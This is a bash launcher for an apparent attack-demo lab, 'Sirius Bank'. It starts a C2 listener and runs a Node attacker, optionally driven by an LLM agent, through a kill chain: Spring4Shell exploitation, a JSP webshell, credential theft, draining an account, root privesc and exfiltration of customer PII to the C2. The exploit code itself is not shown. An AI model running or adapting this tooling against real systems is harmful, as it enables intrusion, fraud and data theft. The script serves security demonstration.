#!/usr/bin/env bash
# =============================================================================
# Sirius Bank — fire the kill chain (non-containerized attacker).
# =============================================================================
# Native replacement for attacker/attack.sh (which runs the sirius image in
# Docker). Runs the sirius attacker directly via Node, using the always-on C2
# listener installed by ./install.sh. Fires the full kill chain at the bank:
#
#   recon -> Spring4Shell (CVE-2022-22965) -> JSP webshell RCE -> DB creds ->
#   drain the victim -> privesc to root -> dump customer PII -> exfil to C2.
#
# USAGE
#   sudo deploy/vm/attacker/run.sh --target http://<bank-vm-ip>
#   ANTHROPIC_API_KEY=sk-ant-... sudo -E deploy/vm/attacker/run.sh -t http://<bank>  # LLM mode
#   sudo deploy/vm/attacker/run.sh --target http://<bank> --scripted                 # force scripted
#   sudo deploy/vm/attacker/run.sh --target http://<win-bank> --windows              # Windows target
#   sudo deploy/vm/attacker/run.sh --stop                                            # stop C2
#
# DEMO ONLY — run only against the lab bank you control.
# =============================================================================
set -euo pipefail

APP_DIR="${APP_DIR:-/opt/sirius/app}"
C2_SERVICE="${C2_SERVICE:-sirius-c2}"

# ---- config (env or flags) --------------------------------------------------
TARGET_URL="${TARGET_URL:-}"
C2_HOST="${C2_HOST:-}"
C2_PORT="${C2_PORT:-9000}"
SIRIUS_MODEL="${SIRIUS_MODEL:-claude-opus-4-8}"
ANTHROPIC_API_KEY="${ANTHROPIC_API_KEY:-}"
# The drain/dump psql commands run ON THE BANK BOX via the webshell, where
# Postgres is local — so the attacker must build them with host 127.0.0.1
# (the k8s "db" service name does not exist on a VM).
DB_HOST="${DB_HOST:-127.0.0.1}"
# OS of the victim bank box: "linux" (default) or "windows". Windows drives the
# deploy/vm-windows target — flips the webshell shell, paths, and privesc/exfil.
TARGET_OS="${TARGET_OS:-linux}"
SCRIPTED=0
STOP=0

C_R=$'\033[1;31m'; C_Y=$'\033[33m'; C_0=$'\033[0m'
say()  { echo "${C_R}[run.sh]${C_0} $*"; }
warn() { echo "${C_Y}[run.sh] WARN:${C_0} $*" >&2; }
die()  { echo "${C_R}[run.sh] ERROR:${C_0} $*" >&2; exit 1; }

usage() {
  sed -n '2,20p' "$0" | sed 's/^# \{0,1\}//'
  exit "${1:-0}"
}

while [[ $# -gt 0 ]]; do
  case "$1" in
    --target|-t)  TARGET_URL="$2"; shift 2 ;;
    --target=*)   TARGET_URL="${1#*=}"; shift ;;
    --c2-host)    C2_HOST="$2"; shift 2 ;;
    --c2-port)    C2_PORT="$2"; shift 2 ;;
    --target-os)  TARGET_OS="$2"; shift 2 ;;
    --windows)    TARGET_OS="windows"; shift ;;
    --scripted)   SCRIPTED=1; shift ;;
    --stop)       STOP=1; shift ;;
    -h|--help)    usage 0 ;;
    *) echo "unknown argument: $1" >&2; usage 1 ;;
  esac
done

# root helper (systemctl needs it; the node attack itself does not).
if [[ "$(id -u)" -eq 0 ]]; then SUDO=""; else SUDO="sudo"; fi

# ---- teardown ---------------------------------------------------------------
if [[ "$STOP" -eq 1 ]]; then
  say "stopping C2 listener (${C2_SERVICE})..."
  $SUDO systemctl stop "$C2_SERVICE" || true
  say "done."
  exit 0
fi

# ---- validation -------------------------------------------------------------
[[ -n "$TARGET_URL" ]] || { echo "TARGET_URL is required (use --target http://<bank>)"; usage 1; }
TARGET_URL="${TARGET_URL%/}"
[[ -x "$APP_DIR/src/index.js" || -f "$APP_DIR/src/index.js" ]] || \
  die "sirius app not found at ${APP_DIR} — run install.sh first"

# ---- detect the callback IP (source addr on the default route) --------------
detect_ip() {
  ip -4 route get 1.1.1.1 2>/dev/null \
    | awk '{for(i=1;i<=NF;i++) if($i=="src"){print $(i+1); exit}}'
}
if [[ -z "$C2_HOST" ]]; then
  C2_HOST="$(detect_ip || true)"
  [[ -n "${C2_HOST:-}" ]] || C2_HOST="$(hostname -I 2>/dev/null | awk '{print $1}')"
fi
[[ -n "${C2_HOST:-}" ]] || die "could not auto-detect this host's IP; pass --c2-host <ip>"
C2_URL="http://${C2_HOST}:${C2_PORT}"

say "target : ${TARGET_URL}  (${TARGET_OS})"
say "c2     : ${C2_URL}  (exfil lands on this box)"
if [[ -n "$ANTHROPIC_API_KEY" && "$SCRIPTED" -eq 0 ]]; then
  say "mode   : LLM agent (${SIRIUS_MODEL})"
else
  say "mode   : scripted (deterministic)"
fi

# ---- ensure the C2 listener is up -------------------------------------------
if ! $SUDO systemctl is-active --quiet "$C2_SERVICE"; then
  say "starting C2 listener (${C2_SERVICE})..."
  $SUDO systemctl start "$C2_SERVICE"
  sleep 1
fi

# ---- preflight reachability -------------------------------------------------
say "preflight: bank reachability (${TARGET_URL}/api/health)..."
if curl -fsS --max-time 8 "${TARGET_URL}/api/health" >/dev/null 2>&1; then
  say "  bank is reachable."
else
  warn "could not reach ${TARGET_URL}/api/health from this box — attack may fail."
fi
say "preflight: local C2 listener..."
if curl -fsS --max-time 5 "http://127.0.0.1:${C2_PORT}/" >/dev/null 2>&1; then
  say "  C2 is up."
else
  warn "local C2 check failed; continuing anyway."
fi
warn "the bank box must reach ${C2_URL} for exfil — allow inbound ${C2_PORT}/tcp here."

# ---- fire the kill chain ----------------------------------------------------
echo
say "launching the kill chain..."
echo
ATTACK_ENV=(
  "TARGET_URL=${TARGET_URL}"
  "C2_URL=${C2_URL}"
  "C2_HOST=${C2_HOST}"
  "C2_PORT=${C2_PORT}"
  "DB_HOST=${DB_HOST}"
  "TARGET_OS=${TARGET_OS}"
)
ATTACK_ARGS=(attack)
if [[ -n "$ANTHROPIC_API_KEY" && "$SCRIPTED" -eq 0 ]]; then
  ATTACK_ENV+=("ANTHROPIC_API_KEY=${ANTHROPIC_API_KEY}" "SIRIUS_MODEL=${SIRIUS_MODEL}")
else
  [[ "$SCRIPTED" -eq 1 ]] && ATTACK_ARGS+=(--scripted)
fi

set +e
env "${ATTACK_ENV[@]}" node "$APP_DIR/src/index.js" "${ATTACK_ARGS[@]}"
rc=$?
set -e

# ---- show what the C2 received ----------------------------------------------
echo
say "C2 listener log (exfil received on this box):"
echo "----------------------------------------------------------------------"
$SUDO journalctl -u "$C2_SERVICE" --no-pager -n 40 2>/dev/null || true
echo "----------------------------------------------------------------------"
echo
if [[ $rc -eq 0 ]]; then
  say "engagement complete. Stop the C2 with: $0 --stop"
else
  warn "attacker exited with code ${rc} — check the kill-chain output above."
fi
exit "$rc"
